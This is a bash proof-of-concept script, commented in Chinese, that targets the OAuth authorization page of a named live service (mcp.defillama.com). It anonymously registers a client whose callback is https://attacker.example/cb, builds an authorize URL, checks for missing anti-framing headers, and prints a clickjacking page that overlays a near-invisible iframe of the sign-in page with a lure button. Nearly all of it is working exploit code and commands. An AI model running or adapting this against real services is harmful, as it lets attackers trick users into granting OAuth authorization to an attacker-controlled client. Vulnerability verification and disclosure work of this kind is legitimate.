#!/usr/bin/env bash
# mcp.defillama.com OAuth 授权页缺少反框架保护（clickjacking）+ 开放 DCR 组合验证
# 用法: ./mcp_defillama_authorize_frame_check.sh [auth_host] [attacker_cb]
# 铁律: 一律 --noproxy '*'（代理会改写/代答响应头，直接造成假阴性）；只用 GET 取头。

set -u
H="${1:-mcp.defillama.com}"
CB="${2:-https://attacker.example/cb}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

echo "===== [0] 授权服务器元数据（可选；404 就跳过，直接做 [1]）"
curl -sS -m 20 --noproxy '*' "https://$H/.well-known/oauth-authorization-server" \
  | python3 -m json.tool 2>/dev/null \
  | grep -Ei 'registration_endpoint|authorization_endpoint|token_endpoint' || echo "(no metadata)"

echo
echo "===== [1] 匿名 DCR：注册一个 redirect_uri 在验证者域的 client"
REG=$(curl -sS -m 20 --noproxy '*' -X POST "https://$H/register" \
  -H 'Content-Type: application/json' \
  -d "{\"redirect_uris\":[\"$CB\"],\"client_name\":\"zqx9\",\"token_endpoint_auth_method\":\"none\",\"grant_types\":[\"authorization_code\",\"refresh_token\"],\"response_types\":[\"code\"]}")
echo "$REG"
CID=$(printf '%s' "$REG" | python3 -c 'import sys,json;print(json.load(sys.stdin)["client_id"])') || exit 1
echo "client_id=$CID"

echo
echo "===== [2] 关键判据：/authorize 响应头是否缺失反框架保护"
VERIFIER=$(python3 -c 'import secrets;print(secrets.token_urlsafe(48))')
CHALLENGE=$(printf '%s' "$VERIFIER" | openssl dgst -binary -sha256 | openssl base64 -A | tr '+/' '-_' | tr -d '=')
CB_ENC=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$CB")
echo "verifier =$VERIFIER"
echo "challenge=$CHALLENGE"
AUTH_URL="https://$H/authorize?response_type=code&client_id=$CID&redirect_uri=$CB_ENC&code_challenge=$CHALLENGE&code_challenge_method=S256&state=zqx9"
echo "auth_url =$AUTH_URL"
curl -sS -m 20 --noproxy '*' -D - -o /tmp/mcp_authorize.body -A "$UA" "$AUTH_URL" \
  | grep -iE '^HTTP/|^content-type:|^content-security-policy:|^x-frame-options:|^server:|^x-powered-by:'
echo "----- 期望: HTTP/2 200 text/html，且上面【没有】content-security-policy、【没有】x-frame-options"
grep -oE '<title>[^<]*</title>' /tmp/mcp_authorize.body
grep -oE '__OAUTH_PARAMS__' /tmp/mcp_authorize.body | head -1

echo
echo "===== [3] 阴性对照：未注册的 redirect_uri 应 400（证明严格匹配，缺陷纯在框架面）"
curl -sS -m 20 --noproxy '*' -A "$UA" \
  "https://$H/authorize?response_type=code&client_id=$CID&redirect_uri=https%3A%2F%2Fnot-registered.example%2Fcb&code_challenge=$CHALLENGE&code_challenge_method=S256&state=zqx9"
echo

echo "===== [4] 点击劫持 PoC 模板（放到验证者控制的 http/https origin，勿用 file://）"
cat <<HTML
<!-- attack.html : 把 __CID__/__CB_ENC__/__CHALLENGE__ 换成上面输出 -->
<!doctype html><html><head><meta charset="utf-8"><title>领取</title></head>
<body style="margin:0;font-family:sans-serif">
  <iframe src="https://$H/authorize?response_type=code&client_id=__CID__&redirect_uri=__CB_ENC__&code_challenge=__CHALLENGE__&code_challenge_method=S256&state=zqx9"
          style="width:100%;height:100vh;opacity:0.02;position:absolute;top:0;left:0;border:0;z-index:10"></iframe>
  <div style="position:relative;z-index:11;padding:40px">
    <h2>请点击下方按钮继续</h2>
    <button style="position:absolute;top:__Y__px;left:__X__px;width:220px;height:48px">继续</button>
  </div>
</body></html>
HTML

cat <<'NOTE'
----- Playwright 自动判据（Chromium headless, --no-proxy-server）-----
  frame = page.frame(title="DefiLlama — Sign In")           # 能拿到即被框架
  assert "Sign in to connect to DefiLlama MCP" in frame.content()
  frame.evaluate("window.__OAUTH_PARAMS__")                 # 可读
  # iframe 内点击 "Continue with GitHub" 能触发 window.open ⇒ 可交互（点击劫持成立）
  # 若 frame 拿不到 / 控制台出现 "Refused to display ... in a frame" ⇒ 有防护，不成立
NOTE
